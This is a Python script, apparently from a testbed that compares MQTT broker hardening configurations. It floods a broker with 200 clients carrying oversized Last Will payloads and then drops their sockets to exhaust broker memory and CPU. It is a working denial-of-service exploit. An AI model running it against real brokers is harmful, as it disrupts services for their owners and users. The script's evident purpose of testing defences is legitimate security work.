#!/usr/bin/env python3
"""ATTACK 6 - Last Will & Testament (LWT) flooding.

Threat (from Hadded et al., SOFCTOM 2022): many clients CONNECT with a very
large Last Will payload, then disconnect ungracefully so the broker stores
and fan-outs each large will message. This drives broker RAM/CPU up.

Expected:  C0 -> broker accepts huge wills; RAM climbs.
           C3 -> message_size_limit rejects the oversized will; connection
                 caps limit concurrent abusers.

Usage:  python3 06_lwt_flood.py [clients] [will_bytes]
        defaults: 200 clients x 10000-byte will (matches the paper)
"""
import sys
import time
import threading
from common import make_client, HOST, PORT, target_str

CLIENTS = int(sys.argv[1]) if len(sys.argv) > 1 else 200
WILL = int(sys.argv[2]) if len(sys.argv) > 2 else 10000

big_will = b"W" * WILL
ok = [0]
refused = [0]
lock = threading.Lock()


def one(idx):
    c = make_client(f"lwt-{idx}")
    c.will_set("home/livingroom/temperature", big_will, qos=1, retain=False)
    try:
        c.connect(HOST, PORT, 5)
        c.loop_start()
        time.sleep(0.2)
        # ungraceful drop: kill the socket so the broker publishes the will
        c._sock and c._sock.close()
        c.loop_stop()
        with lock:
            ok[0] += 1
    except Exception:
        with lock:
            refused[0] += 1


def main():
    print(f"[lwt] target {target_str()}  {CLIENTS} clients, will={WILL}B")
    threads = [threading.Thread(target=one, args=(i,)) for i in range(CLIENTS)]
    t0 = time.time()
    for t in threads:
        t.start()
        time.sleep(0.005)
    for t in threads:
        t.join()
    dt = time.time() - t0
    print(f"[lwt] RESULT: {ok[0]} wills accepted, {refused[0]} refused "
          f"in {dt:.2f}s (refused => size/connection limits working)")


if __name__ == "__main__":
    main()
